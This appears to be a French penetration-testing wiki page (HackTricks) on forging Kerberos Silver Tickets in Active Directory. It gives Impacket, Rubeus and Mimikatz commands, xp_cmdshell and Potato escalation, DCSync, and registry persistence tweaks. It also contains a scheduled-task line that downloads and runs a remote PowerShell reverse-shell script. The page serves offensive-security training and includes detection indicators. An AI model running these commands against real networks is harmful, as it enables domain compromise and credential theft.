# <span class="translation-source-anchor" id="silver-ticket"></span>Ticket d’argent

{{#include ../../banners/hacktricks-training.md}}



## <span class="translation-source-anchor" id="silver-ticket-1"></span>Ticket Silver

L’attaque par **Silver Ticket** consiste à exploiter des tickets de service dans des environnements Active Directory (AD). Cette méthode repose sur **l’obtention du hachage NTLM d’un compte de service**, comme un compte d’ordinateur, afin de forger un ticket Ticket Granting Service (TGS). Avec ce ticket forgé, un attaquant peut accéder à des services spécifiques du réseau en **usurpant l’identité de n’importe quel utilisateur**, généralement dans le but d’obtenir des privilèges administratifs. Il est souligné que l’utilisation de clés AES pour forger des tickets est plus sûre et moins détectable.<sup>[[1]](#references)[[2]](#references)</sup>

> [!WARNING]
> Les Silver Tickets sont moins détectables que les Golden Tickets, car ils nécessitent uniquement le **hachage du compte de service**, et non celui du compte krbtgt. Cependant, ils sont limités au service spécifique visé. De plus, il suffit de voler le mot de passe d’un utilisateur.
De plus, si vous compromettez le **mot de passe d’un compte associé à un SPN** , vous pouvez l’utiliser pour créer un Silver Ticket usurpant l’identité de n’importe quel utilisateur auprès de ce service.

### <span class="translation-source-anchor" id="modern-kerberos-changes-aes-only-domains"></span>Évolutions modernes de Kerberos (domaines AES uniquement)

- Les mises à jour Windows à partir du **8 novembre 2022 (KB5021131)** privilégient par défaut les **clés de session AES** pour les tickets de service lorsque cela est possible et abandonnent progressivement RC4. Les contrôleurs de domaine devraient être livrés avec RC4 **désactivé par défaut d’ici mi-2026** ; le recours aux hachages NTLM/RC4 pour les Silver Tickets échoue donc de plus en plus souvent avec `KRB_AP_ERR_MODIFIED`. Extrayez toujours les **clés AES** (`aes256-cts-hmac-sha1-96` / `aes128-cts-hmac-sha1-96`) du compte de service cible.<sup>[[5]](#references)</sup>
- Si l’attribut `msDS-SupportedEncryptionTypes` du compte de service est limité à AES, vous devez forger le ticket avec `/aes256` ou `-aesKey` ; RC4 (`/rc4` ou `-nthash`) ne fonctionnera pas, même si vous détenez le hachage NTLM.<sup>[[6]](#references)</sup>
- Les comptes gMSA et les comptes d’ordinateur changent de clé tous les 30 jours ; récupérez la **clé AES actuelle** depuis LSASS, Secretsdump/NTDS ou DCsync avant de forger le ticket.
- OPSEC : la durée de vie par défaut des tickets dans les outils est souvent de **10 ans** ; définissez des durées réalistes (par ex. `-duration 600` minutes) pour éviter d’être détecté en raison d’une durée de vie anormale.<sup>[[6]](#references)</sup>

Différents outils sont utilisés pour la création de tickets selon le système d’exploitation :

### <span class="translation-source-anchor" id="on-linux"></span>Sous Linux

```bash
# Forge with AES instead of RC4 (supports gMSA/machine accounts)
python ticketer.py -aesKey <AES256_HEX> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -spn <SERVICE_PRINCIPAL_NAME> <USER>
# or read key directly from a keytab (useful when only keytab is obtained)
python ticketer.py -keytab service.keytab -spn <SPN> -domain <DOMAIN> -domain-sid <DOMAIN_SID> <USER>

# shorten validity for stealth
python ticketer.py -aesKey <AES256_HEX> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -spn cifs/<HOST_FQDN> -duration 480 <USER>

export KRB5CCNAME=/root/impacket-examples/<TICKET_NAME>.ccache
python psexec.py <DOMAIN>/<USER>@<TARGET> -k -no-pass
```

### <span class="translation-source-anchor" id="on-windows"></span>Sous Windows

```bash
# Using Rubeus to request a service ticket and inject (works when you already have a TGT)
# /ldap option is used to get domain data automatically
rubeus.exe asktgs /user:<USER> [/aes256:<HASH> /aes128:<HASH> /rc4:<HASH>] \
  /domain:<DOMAIN> /ldap /service:cifs/<TARGET_FQDN> /ptt /nowrap /printcmd

# Forging the ticket directly with Mimikatz (silver ticket => /service + /target)
mimikatz.exe "kerberos::golden /domain:<DOMAIN> /sid:<DOMAIN_SID> \
  /aes256:<HASH> /user:<USER> /service:<SERVICE> /target:<TARGET> /ptt"
# RC4 still works only if the DC and service accept RC4
mimikatz.exe "kerberos::golden /domain:<DOMAIN> /sid:<DOMAIN_SID> \
  /rc4:<HASH> /user:<USER> /service:<SERVICE> /target:<TARGET> /ptt"

# Inject an already forged kirbi
mimikatz.exe "kerberos::ptt <TICKET_FILE>"
.\Rubeus.exe ptt /ticket:<TICKET_FILE>

# Obtain a shell
.\PsExec.exe -accepteula \\<TARGET> cmd
```

Le service CIFS est présenté comme une cible courante pour accéder au système de fichiers de la victime, mais d’autres services, tels que HOST et RPCSS, peuvent également être exploités pour exécuter des tâches et des requêtes WMI.

### <span class="translation-source-anchor" id="example-mssql-service-mssqlsvc--potato-to-system"></span>Exemple : service MSSQL (MSSQLSvc) + Potato pour obtenir SYSTEM

Si vous possédez le hachage NTLM (ou la clé AES) du compte auquel appartient un **SPN SQL enregistré exact**, un ticket de service forgé peut être accepté par ce service. La classe de service et le nom d’hôte du ticket doivent correspondre au SPN réel ; ne supposez pas que toutes les installations utilisent `MSSQLSvc/`. L’identité revendiquée doit également correspondre à une connexion SQL disposant des autorisations nécessaires pour activer et exécuter `xp_cmdshell`. Les commandes `xp_cmdshell` qui s’exécutent correctement utilisent l’identité du processus du service SQL (ou un proxy configuré pour les appelants qui ne sont pas sysadmin). Examinez ce **jeton de processus** pour vérifier que `SeImpersonatePrivilege` est activé avant d’envisager une méthode Potato distincte ; une configuration de service ou un SPN ne suffit pas à le prouver.<sup>[[4]](#references)</sup>

```bash
# Forge a silver ticket for MSSQLSvc (AES example)
python ticketer.py -aesKey <SQLSVC_AES256> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -spn MSSQLSvc/<host.fqdn>:1433 administrator
export KRB5CCNAME=$PWD/administrator.ccache

# Connect to SQL using Kerberos and run commands via xp_cmdshell
impacket-mssqlclient -k -no-pass <DOMAIN>/administrator@<host.fqdn>:1433 \
  -q "EXEC sp_configure 'show advanced options',1;RECONFIGURE;EXEC sp_configure 'xp_cmdshell',1;RECONFIGURE;EXEC xp_cmdshell 'whoami'"
```

- Si le contexte obtenu dispose de SeImpersonatePrivilege (ce qui est souvent le cas pour les comptes de service), utilisez une variante de Potato pour obtenir les privilèges SYSTEM :

```bash
# On the target host (via xp_cmdshell or interactive), run e.g. PrintSpoofer/GodPotato
PrintSpoofer.exe -c "cmd /c whoami"
# or
GodPotato -cmd "cmd /c whoami"
```

Plus de détails sur l’exploitation de MSSQL et l’activation de xp_cmdshell :

{{#ref}}
abusing-ad-mssql.md
{{#endref}}

Présentation des techniques Potato :

{{#ref}}
../windows-local-privilege-escalation/roguepotato-and-printspoofer.md
{{#endref}}

## <span class="translation-source-anchor" id="available-services"></span>Services disponibles

| Type de service                               | Tickets Silver pour les services                                                     |
| ------------------------------------------ | -------------------------------------------------------------------------- |
| WMI                                        | <p>HÔTE</p><p>RPCSS</p>                                                    |
| Accès à distance PowerShell                        | <p>HOST</p><p>HTTP</p><p>Selon le système d’exploitation, également :</p><p>WSMAN</p><p>RPCSS</p> |
| WinRM                                      | <p>HOST</p><p>HTTP</p><p>Dans certains cas, vous pouvez simplement demander : WINRM</p> |
| Tâches planifiées                            | HÔTE                                                                       |
| Partage de fichiers Windows, également psexec            | CIFS                                                                       |
| Opérations LDAP, y compris DCSync           | LDAP                                                                       |
| Outils d’administration de serveur à distance Windows | <p>RPCSS</p><p>LDAP</p><p>CIFS</p>                                         |
| Tickets Golden                             | krbtgt                                                                     |

Avec **Rubeus** , vous pouvez **demander tous** ces tickets à l’aide du paramètre :

- `/altservice:host,RPCSS,http,wsman,cifs,ldap,krbtgt,winrm`

### <span class="translation-source-anchor" id="silver-tickets-event-ids"></span>Tickets Silver — ID d’événement

- 4624 : ouverture de session du compte
- 4634 : fermeture de session du compte
- 4672 : ouverture de session administrateur
- **L’absence d’événements 4768/4769 préalables sur le contrôleur de domaine** pour le même client/service est un indicateur courant de la présentation directe d’un TGS falsifié au service.
- Une durée de vie anormalement longue du ticket ou un type de chiffrement inattendu (RC4 alors que le domaine impose AES) ressort également des données 4769/4624.

## <span class="translation-source-anchor" id="persistence"></span>Persistance

Pour éviter que les machines ne changent leur mot de passe tous les 30 jours, définissez  `HKLM\SYSTEM\CurrentControlSet\Services\Netlogon\Parameters\DisablePasswordChange = 1` ou vous pouvez définir `HKLM\SYSTEM\CurrentControlSet\Services\NetLogon\Parameters\MaximumPasswordAge` à une valeur supérieure à 30 jours afin d’indiquer la période de rotation pendant laquelle le mot de passe des machines doit être changé.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="abusing-service-tickets"></span>Détournement de tickets de service

Dans les exemples suivants, imaginons que le ticket est récupéré en usurpant le compte administrateur.

### CIFS

Avec ce ticket, vous pourrez accéder aux dossiers `C$` et `ADMIN$` via **SMB** (s’ils sont accessibles) et copier des fichiers dans une partie du système de fichiers distant, par exemple en procédant ainsi :

```bash
dir \\vulnerable.computer\C$
dir \\vulnerable.computer\ADMIN$
copy afile.txt \\vulnerable.computer\C$\Windows\Temp
```

Vous pourrez également obtenir un shell sur l’hôte ou exécuter des commandes arbitraires à l’aide de **psexec** :


{{#ref}}
../lateral-movement/psexec-and-winexec.md
{{#endref}}

### <span class="translation-source-anchor" id="host"></span>HÔTE

Avec cette autorisation, vous pouvez créer des tâches planifiées sur des ordinateurs distants et exécuter des commandes arbitraires :

```bash
#Check you have permissions to use schtasks over a remote server
schtasks /S some.vuln.pc
#Create scheduled task, first for exe execution, second for powershell reverse shell download
schtasks /create /S some.vuln.pc /SC weekly /RU "NT Authority\System" /TN "SomeTaskName" /TR "C:\path\to\executable.exe"
schtasks /create /S some.vuln.pc /SC Weekly /RU "NT Authority\SYSTEM" /TN "SomeTaskName" /TR "powershell.exe -c 'iex (New-Object Net.WebClient).DownloadString(''http://172.16.100.114:8080/pc.ps1''')'"
#Check it was successfully created
schtasks /query /S some.vuln.pc
#Run created schtask now
schtasks /Run /S mcorp-dc.moneycorp.local /TN "SomeTaskName"
```

### <span class="translation-source-anchor" id="host--rpcss"></span>HÔTE + RPCSS

Avec ces tickets, vous pouvez **exécuter WMI sur le système victime** :

```bash
#Check you have enough privileges
Invoke-WmiMethod -class win32_operatingsystem -ComputerName remote.computer.local
#Execute code
Invoke-WmiMethod win32_process -ComputerName $Computer -name create -argumentlist "$RunCommand"

#You can also use wmic
wmic remote.computer.local list full /format:list
```

Trouvez **plus d’informations sur wmiexec** sur la page suivante :


{{#ref}}
../lateral-movement/wmiexec.md
{{#endref}}

### <span class="translation-source-anchor" id="host--wsman-winrm"></span>HÔTE + WSMAN (WINRM)

Avec un accès WinRM à un ordinateur, vous pouvez **y accéder** et même obtenir un PowerShell :

```bash
New-PSSession -Name PSC -ComputerName the.computer.name; Enter-PSSession PSC
```

Consultez la page suivante pour découvrir **d’autres façons de vous connecter à un hôte distant avec WinRM** :


{{#ref}}
../lateral-movement/winrm.md
{{#endref}}

> [!WARNING]
> Notez que **WinRM doit être activé et en écoute** sur l’ordinateur distant pour pouvoir y accéder.

### LDAP

Avec ce privilège, vous pouvez vider la base de données du contrôleur de domaine à l’aide de **DCSync** :

```
mimikatz(commandline) # lsadump::dcsync /dc:pcdc.domain.local /domain:domain.local /user:krbtgt
```

**En savoir plus sur DCSync** à la page suivante :


{{#ref}}
dcsync.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Kerberos : tickets Silver - ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/kerberos-silver-tickets)
- [2] [Kerberos (II) : comment attaquer Kerberos ? - Tarlogic](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [3] [Processus de mot de passe du compte ordinateur - Microsoft Tech Community](https://techcommunity.microsoft.com/blog/askds/machine-account-password-process/396027)
- [4] [HTB Sendai – 0xdf : ticket Silver + parcours Potato](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [5] [KB5021131 : renforcement de Kerberos et abandon de RC4](https://support.microsoft.com/en-us/topic/kb5021131-how-to-manage-the-kerberos-protocol-changes-related-to-cve-2022-37966-fd837ac3-cdec-4e76-a6ec-86e67501407d)
- [6] [Options actuelles d’Impacket ticketer.py (AES/keytab/durée)](https://kb.offsec.nl/tools/framework/impacket/ticketer-py/)

{{#include ../../banners/hacktricks-training.md}}
